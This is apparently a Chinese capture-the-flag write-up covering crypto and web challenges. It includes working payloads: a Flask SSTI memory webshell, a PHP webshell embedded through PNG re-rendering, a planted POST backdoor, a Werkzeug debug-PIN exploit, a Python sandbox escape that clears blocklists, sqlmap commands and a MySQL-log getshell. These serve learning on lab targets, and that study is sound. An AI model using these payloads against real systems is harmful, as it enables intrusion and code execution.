flag = bytes.fromhex(hex(seed)[2:]).decode()
print(flag)  # Outputs the original flag
```

## web

### 小小cms

先试了/admin，有登录窗口，默认密码登陆，简单搜查一下，有个数据库里面插入了flag，dump下来发现是假的flag，然后创建了一个用户试了一下前端传马看看是否执行，不行，没办法去搜了一下7.0的漏洞，直接按照这个url进行shell的https://blog.csdn.net/shelter1234567/article/details/138524342，最后上截图

![18](./images/17.webp)

### love_flask

简单的ssti的内存马，测试是没有回显的，我尝试了两种方法，一种是内部弹shell给我vps没有成功，还有一种是直接执行rce，上马

```python
{{ url_for.__globals__['__builtins__']['eval']("app.add_url_rule('/orange', 'orange', lambda :__import__('os').popen(_request_ctx_stack.top.request.args.get('cmd', 'whoami')).read())", {'_request_ctx_stack': url_for.__globals__['_request_ctx_stack'], 'app': url_for.__globals__['current_app']}) }}
```

![19](./images/18.webp)

### 拜师之旅·番外

png的二次渲染，上脚本

```php
<?php
$p = array(0xa3, 0x9f, 0x67, 0xf7, 0x0e, 0x93, 0x1b, 0x23,
           0xbe, 0x2c, 0x8a, 0xd0, 0x80, 0xf9, 0xe1, 0xae,
           0x22, 0xf6, 0xd9, 0x43, 0x5d, 0xfb, 0xae, 0xcc,
           0x5a, 0x01, 0xdc, 0x5a, 0x01, 0xdc, 0xa3, 0x9f,
           0x67, 0xa5, 0xbe, 0x5f, 0x76, 0x74, 0x5a, 0x4c,
           0xa1, 0x3f, 0x7a, 0xbf, 0x30, 0x6b, 0x88, 0x2d,
           0x60, 0x65, 0x7d, 0x52, 0x9d, 0xad, 0x88, 0xa1,
           0x66, 0x44, 0x50, 0x33);

$img = imagecreatetruecolor(32, 32);

for ($y = 0; $y < sizeof($p); $y += 3) {
   $r = $p[$y];
   $g = $p[$y+1];
   $b = $p[$y+2];
   $color = imagecolorallocate($img, $r, $g, $b);
   imagesetpixel($img, round($y / 3), 0, $color);
}

imagepng($img,'./1.png');
?>
```

执行0=system和post发包1=cat /flag

然后ctrl+s保存图片用记事本看得到flag

![20](./images/19.webp)

### hacked_website(复现)

当时扫到了`www.zip`，下载可以看文件，~~然后就没思路了~~当时没想到用d盾扫一下

![21](./images/20.webp)

可以发现是有后面的，定位一下关键文件

文件里有这个门

```php
 <?php $a = 'sys';$b = 'tem';$x = $a.$b;if (!isset($_POST['SH'])) {$z = "''";} else $z = $_POST['SH'];?>
```

/admin里面登陆一下，fuzz一下密码

![22](./images/21.webp)

到对应的php里面输入得到flag~~明明挺简单的为什么没想到解法~~，当时全在往typecho的cve里面想

![23](./images/22.webp)

### 顰(复现)

应该考察的就是算pin，写题的时候其他的数据都找到了没找到`console`，不明白为什么不触发orz

官p给了一个链接[调试应用程序 — Werkzeug 中文文档 （3.0.x） (palletsprojects.com)](https://werkzeug.palletsprojects.com/en/stable/debug/)

```markdown
By default, , any subdomain, and are trusted. will trust its argument as well. To change this further, use the debug middleware directly rather than through .localhost.localhost127.0.0.1run_simplehostnameuse_debugger=True
```

需要host是`127.0.0.1`添加header `Host:127.0.0.1`剩余的正常都可以找到

![24](./images/23.webp)

```markdown
/sys/class/net/eth0/address---->b6:45:6c:7d:2e:b1 #mac
/proc/sys/kernel/random/boot_id----->d45a88e1-3fe4-4156-9e59-3864587b7c87 #private
/proc/self/cgroup		----->0::/
/../../../../../../../etc/passwd----->root:x:0:0:root:/root:/bin/  #pub
/usr/local/lib/python3.10/site-packages/werkzeug/debug/__init__.py #挨个试
```

算pin的exp

```python
import hashlib
from itertools import chain

def mac_to_decimal(mac_address):
    hex_pairs = mac_address.split(':')
    decimal_value = 0
    # 将每个十六进制对转换为十进制并累加
    for hex_pair in hex_pairs:
        decimal_value = (decimal_value << 8) + int(hex_pair, 16)
    return decimal_value

mac_address = "b6:45:6c:7d:2e:b1"  # /sys/class/net/eth0/address

# 调用函数将 MAC 地址转换为十进制数值
mac = str(mac_to_decimal(mac_address))

probably_public_bits = [
    'root'  # username 可通过/etc/passwd获取
    'flask.app',  # modname默认值
    'Flask',  # 默认值
    '/usr/local/lib/python3.10/site-packages/flask/app.py'
]

private_bits = [
    mac,  # mac地址十进制
    'd45a88e1-3fe4-4156-9e59-3864587b7c87'
    # /proc/sys/kernel/random/boot_id + /proc/self/cgroup  (name=systemd:) /proc/self/cgroup为空不用看
]

h = hashlib.sha1()
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode('utf-8')
    h.update(bit)
h.update(b'cookiesalt')

cookie_name = '__wzd' + h.hexdigest()[:20]

num = None
if num is None:
    h.update(b'pinsalt')
    num = ('%09d' % int(h.hexdigest(), 16))[:9]

rv = None
if rv is None:
    for group_size in 5, 4, 3:
        if len(num) % group_size == 0:
            rv = '-'.join(num[x:x + group_size].rjust(group_size, '0')
                          for x in range(0, len(num), group_size))
            break
    else:
        rv = num

print(rv)
```

因为每个请求都要host,可以看源码提交

```bash
?__debugger__=yes&cmd=pinauth&pin=293-579-492&s=EiqMhkW0qaOHzFnqNEn3
```

获取cookie

```markdown
__wzd6bde80ed812309855c21=1730390066|aad426b2f48c
```

![25](./images/24.webp)

# week4

## crypto

### MT19937

```python
import hashlib
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
import ast

class MT19937:
    def __init__(self, state=None):
        self.w, self.n, self.m, self.r = 32, 624, 397, 31
        self.a = 0x9908B0DF
        self.u, self.d = 11, 0xFFFFFFFF
        self.s, self.b = 7, 0x9D2C5680
        self.t, self.c = 15, 0xEFC60000
        self.l = 18
        self.index = self.n

        if state:
            # 确保状态数组长度为624
            self.MT = list(state)
            while len(self.MT) < self.n:
                self.MT.append(0)
            self.MT = self.MT[:self.n]
        else:
            self.MT = [0] * self.n
    def twist(self):
        lower_mask = (1 << self.r) - 1
        upper_mask = (~lower_mask) & 0xFFFFFFFF

        for i in range(self.n):
            x = (self.MT[i] & upper_mask) | (self.MT[(i + 1) % self.n] & lower_mask)
            xA = x >> 1
            if x & 1:
                xA ^= self.a
            self.MT[i] = self.MT[(i + self.m) % self.n] ^ xA
        self.index = 0

    def extract_number(self):
        if self.index >= self.n:
            self.twist()

        y = self.MT[self.index]
        y = y ^ ((y >> self.u) & self.d)
        y = y ^ ((y << self.s) & self.b)
        y = y ^ ((y << self.t) & self.c)
        y = y ^ (y >> self.l)

        self.index += 1
        return y & 0xFFFFFFFF

def untemper(y):
    y = y & 0xFFFFFFFF

    # Reverse right shift 18
    y = y ^ (y >> 18)

    # Reverse left shift 15 and mask
    temp = y
    for i in range(2):
        temp = y ^ ((temp << 15) & 0xEFC60000)
    y = temp

    # Reverse left shift 7 and mask
    temp = y
    for i in range(4):
        temp = y ^ ((temp << 7) & 0x9D2C5680)
    y = temp

    # Reverse right shift 11
    temp = y
    for i in range(3):
        temp = y ^ (temp >> 11)
    y = temp

    return y & 0xFFFFFFFF

def predict_next(outputs, num_predict):
    state = [untemper(x) for x in outputs]
    mt = MT19937(state)

    predicted = []
    for _ in range(num_predict):
        predicted.append(mt.extract_number())
    return predicted

def solve():
    # Read data.txt
    with open('data.txt', 'r') as f:
        lines = f.readlines()
        K1_outputs = ast.literal_eval(lines[0].strip())
        K2_outputs = ast.literal_eval(lines[1].strip())
        c1 = ast.literal_eval(lines[2].strip())
        c2 = ast.literal_eval(lines[3].strip())

    print("Length of K1_outputs:", len(K1_outputs))
    print("Length of K2_outputs:", len(K2_outputs))

    # Calculate cal values
    # 对于K1，我们使用全部624个状态
    cal1 = 0
    next_nums1 = predict_next(K1_outputs, 624)
    cal1 = sum(next_nums1)
    print("cal1 calculated:", cal1)

    # 对于K2，我们只使用前600个状态，但仍需预测156个数
    cal2 = 0
    next_nums2 = predict_next(K2_outputs, 156)  # 624//4 = 156
    cal2 = sum(next_nums2)
    print("cal2 calculated:", cal2)

    def decrypt(cal, ciphertext):
        key = hashlib.sha256(str(cal).encode()).digest()
        cipher = AES.new(key, AES.MODE_ECB)
        return unpad(cipher.decrypt(ciphertext), 16)

    try:
        print("Attempting decryption...")
        m1 = decrypt(cal1, bytes(c1))
        m2 = decrypt(cal2, bytes(c2))
        flag = m1 + m2
        return flag
    except Exception as e:
        print(f"Decryption error: {e}")
        print(f"cal1: {cal1}")
        print(f"cal2: {cal2}")
        return None

if __name__ == '__main__':
    print("Starting solver...")
    flag = solve()
    if flag:
        try:
            print("Flag:", flag.decode())
        except:
            print("Flag (raw):", flag)
    else:
        print("Failed to recover flag")
```

## web(复现)

### 0进制计算器

```python
from flask import Flask, render_template, request, jsonify

app = Flask(__name__)

@app.route('/')
def home():
    return render_template('index.html')

@app.route('/execute', methods=['POST'])
def execute_code():
    data = request.json
    code = data.get('code', '')
    output = executer(code)
    return output

from contextlib import redirect_stdout
from io import StringIO

class StupidInterpreter:
    def __init__(self):
        self.variables = {}

    def interpret(self, code):
        if self.checker(code) == False:
            print("有脏东西！")
            return("")
        commands = code.split(';')
        for command in commands:
            command = command.strip()
            if command:
                self.execute_command(command)

    def execute_command(self, command):
        if '=' in command:
            variable, expression = command.split('=', 1)
            variable = variable.strip()
            result = self.evaluate_expression(expression.strip())
            self.variables[variable] = result
        #执行打印操作
        elif command.startswith('cdhor(') and command.endswith(')'):
            expression = command[6:-1].strip()
            result = self.evaluate_expression(expression)
            print(result)
        else:
            print(f"未知指令: {command}")
            return("")
    def evaluate_expression(self, expression):
        for var, value in self.variables.items():
            expression = expression.replace(var, str(value))
        try:
            return eval(expression, {}, {})
        except Exception as e:
            print(f"执行出错: {e}")
            return None

    def checker(self, string):
        try:
            string.encode("ascii")
        except UnicodeEncodeError:
            return False
        allow_chr = '0cdhor+-*/=()"\'; '
        for char in string:
            if char not in allow_chr:
                return False

def executer(code):
    outputIO = StringIO()
    interpreter = StupidInterpreter()
    with redirect_stdout(outputIO):
        interpreter.interpret(code)
    output = outputIO.getvalue()
    return(output)

if __name__ == '__main__':
    app.run(debug=False)
```

```python
        allow_chr = '0cdhor+-*/=()"\'; '
```

这是运行通过的字符，`eval`可以执行的一是"=“号右侧的部分，二是cdhor()内的部分

cdhor刚好可以组成chr和ord，可以利用这两个函数来组成任意字符。chr(ord())形式的代码可以在等号右侧被转换为需要执行的代码后，再经过cdhor()执行并输出结果

```python
def generate_char(char):
    char_ascii_bin = str(bin(ord(char)))
    result = []
    index = len(char_ascii_bin) - 1
    for a in char_ascii_bin:
        if index == 0 and a == "1":
            result.append("(ord('*')-ord(')'))")
            break
        if index != 0 and a == "1":
            mid_res = ["(ord('*')-ord('('))" for i in range(index)]
            result.append("*".join(mid_res))
        index -= 1
    return("+".join(result))

def generate_sentence(string):
    char_expressions = ["chr(" + generate_char(char) + ")" for char in string]
    sentence_expression = "+".join(char_expressions)
    return(sentence_expression)

# 定义字符串
sentence = """__import__('os').popen('cat /fl44gggg').read()"""

# 生成表达式
generated_expression = generate_sentence(sentence)

# 打印生成的表达式
print("Generated Expression:")
print(generated_expression)

# 执行并打印结果
result = eval(generated_expression)
print("\nExecution Result:")
print(result)
```

![26](./images/25.webp)

解密脚本的大致原理是设定了权值，将代码转化为ASCII再转化为二进制的形式，按照给定的权值进行转化，最后再拼接，本地可以测试测试。

### 0进制计算器 pro max

先上源码

```python
from flask import Flask, render_template, request, jsonify
from contextlib import redirect_stdout
from io import StringIO
from sys import addaudithook

audit_enabled = False
dangerous_operation_detected = False

app = Flask(__name__)

@app.route('/')
def home():
    return render_template('index.html')

@app.route('/execute', methods=['POST'])
def execute_code():
    data = request.json
    code = data.get('code', '')
    output = executer(code)
    return output

dangerous_operations = [
    "marshal", "__new__", "process", "os", "sys", "interpreter", "open",
    "cpython", "compile", "gc"
]
dangerous_strings = ["__", "getattr", "exit"]
dangerous_opcodes = ["LOAD_GLOBAL", "IMPORT_NAME", "LOAD_METHOD"]
allowed_functions = ["print"]

class CleverInterpreter:
    def __init__(self):
        self.variables = {}

    def interpret(self, code):
        if self.checker(code) == False:
            print("有脏东西！")
            return("")
        commands = code.split(';')
        for command in commands:
            command = command.strip()
            if command:
                self.execute_command(command)

    def execute_command(self, command):
        if '=' in command:
            variable, expression = command.split('=', 1)
            variable = variable.strip()
            result = self.evaluate_expression(expression.strip())
            self.variables[variable] = result
        # 执行打印操作
        elif command.startswith('cdhor(') and command.endswith(')'):
            expression = command[6:-1].strip()
            result = self.safe_executer('print(' + expression + ')')
            print(result)
        else:
            print(f"未知指令: {command}")
            return("")

    def evaluate_expression(self, expression):
        for var, value in self.variables.items():
            expression = expression.replace(var, str(value))
        try:
            return eval(expression, {}, {})
        except Exception as e:
            print(f"执行出错: {e}")
            return None

    def safe_executer(self, expression):
        global audit_enabled
        output = ""

        def exec_code(code):
            outputIO = StringIO()
            with redirect_stdout(outputIO):
                exec(code, {
                    "__builtins__": None,
                    "print": print
                }, None)
            output = outputIO.getvalue()
            return output

        for var, value in self.variables.items():
            expression = expression.replace(var, str(value))

        if self.clever_checker(expression) == False:
            return("大傻春 你要干什么！")

        code = compile(expression, "<sandbox>", "exec")
        # 启用审计
        audit_enabled = True
        try:
            output = exec_code(code)
        except Exception as e:
            print(f"执行出错: {e}")
        finally:
            # 关闭审计
            audit_enabled = False

        return output

    def checker(self, code):
        allow_chr = '0cdhor+-*/=()"\'; '
        for char in code:
            if char not in allow_chr:
                return False

    def clever_checker(self, code):
        def simple_checker(source):
            try:
                source.encode("ascii")
            except UnicodeEncodeError:
                return False

            for dangerous in dangerous_strings:
                if dangerous in source.lower():
                    print(dangerous)
                    return False

            return True

        def opcode_checker(code):
            from dis import dis
            from io import StringIO

            opcode_output = StringIO()
            dis(code, file=opcode_output)
            opcodes = opcode_output.getvalue().splitlines()
            opcode_output.close()

            for line in opcodes:
                if any(opcode in line for opcode in dangerous_opcodes):
                    if any(func in line for func in allowed_functions):
                        continue
                    print("".join(opcode for opcode in dangerous_opcodes if opcode in line))
                    return False

            return True

        return simple_checker(code) and opcode_checker(code)
def block_wrapper():
    def audit(event, args):
        global audit_enabled, dangerous_operation_detected
        dangerous_operation_detected = False
        if audit_enabled:
            event_info = event + "".join(str(arg) for arg in args)
            event_info_lower = event_info.lower()
            for dangerous in dangerous_operations:
                if dangerous in event_info_lower:
                    global  dangerous_operation
                    dangerous_operation_detected = True
                    dangerous_operation = dangerous
                    return
        else:
            return
    return audit

def executer(code):
    outputIO = StringIO()
    interpreter = CleverInterpreter()
    with redirect_stdout(outputIO):
        interpreter.interpret(code)
    output = outputIO.getvalue()
    if dangerous_operation_detected:
        output = ""
        return ("危险操作: " + dangerous_operation)
    else:
        return(output)

if __name__ == '__main__':
    addaudithook(block_wrapper())
    app.run(debug=False, port=80, host="0.0.0.0")
```

参考文章https://www.cnblogs.com/gaorenyusi/p/18242719

考察的是python栈帧沙箱逃逸(妹听过啊)

三个安全模块是通过遍历下面三个列表对代码进行过滤的，而通过栈帧逃逸，我们可以访问到全局变量，因此只需要获取到全局变量表，将下面三个列表设为空即可

```python
dangerous_operations = [
    "marshal", "__new__", "process", "os", "sys", "interpreter", "open",
    "cpython", "compile", "gc"
]
dangerous_strings = ["__", "getattr", "exit"]
dangerous_opcodes = ["LOAD_GLOBAL", "IMPORT_NAME", "LOAD_METHOD"]
```

注意要把题目里的print闭合，官p说的是在前面的改

先输入

```python
sentence = """0)
def exp():
    def scq():
        yield scq.gi_frame.f_back
    scq = scq()
    frame = [x for x in scq][0]
    frame.f_back.f_back.f_back.f_globals["dangerous_operations"] = []
    frame.f_back.f_back.f_back.f_globals["dangerous_opcodes"] = []
    frame.f_back.f_back.f_back.f_globals["dangerous_strings"] = []
exp()
print(0
"""
```

![27](./images/26.png)

设置完成后就可以直接读取flag

```python
sentence = """0)
def exp():
    def scq():
        yield scq.gi_frame.f_back
    scq = scq()
    frame = [x for x in scq][0]
    gattr = frame.f_back.f_back.f_back.f_globals["_"*2+"builtins"+"_"*2]
    open = gattr.open
    print(open("/fl44gggg", "r").read())
exp()
print(0
"""
```

![28](./images/27.webp)

只是浮现了一下，知识点会放在学习计划中

### 可恶的骗子

官方给了两个解法都学习一下

#### 0x01

![29](./images/28.webp)

聊天记录内url拼接到靶机，显示用手机打开，使用手机ua进行访问

ClickID参数单引号报错，存在sql注入

构造一个ua头

```markdown
Mozilla/5.0 (Linux; Android 12; Pixel 6 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.5735.196 Mobile Safari/537.36
```

```bash
/Xianyu_goods/index.php?ClickID=161'
```

加个单引号发现有sql的报错

用sqlmap跑一下看看

```bash
python sqlmap.py -u http://210.44.150.15:36930/Xianyu_goods/index.php?ClickID=161 --user-agent='Mozilla/5.0 (Linux; Android 12; Pixel 6 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.5735.196 Mobile Safari/537.36' -D root -T admin_user --dump
```

最后的数据是

![30](https://blog.0ran9e.cn/posts/images/shctf/2024/30.png)

`root::shctf_xianyu_password`登入后台

具体getshell流程可以参考这篇[phpMyAdmin利用日志文件GetSHELL-腾讯云开发者社区-腾讯云](https://cloud.tencent.com/developer/article/1540506)

登陆后使用日志写入php代码，首先启用日志

```markdown
Set global general_log = on;
```

接着设置日志路径，扫描后发现Xianyu_goods下有go.php

```markdown
Set global general_log_file = '/var/www/html/Xianyu_goods/go.php';
```

然后执行

```markdown
select '<?php system("cat /flag"); ?>';
```

最后进入对应界面就好了

![31](./images/29.webp)

#### 0x02

根据聊天记录，网上搜索仿咸鱼 转转 交易猫系统源码等关键字，找到此系统源码

下载后使用工具进行审计，发现index.php存在文件包含，通过HTTP参数控制

文件自己审查一下，用常用的工具审一遍。

```bash
/Xianyu_goods/index.php?ClickID=161&HTYP=/flag
```
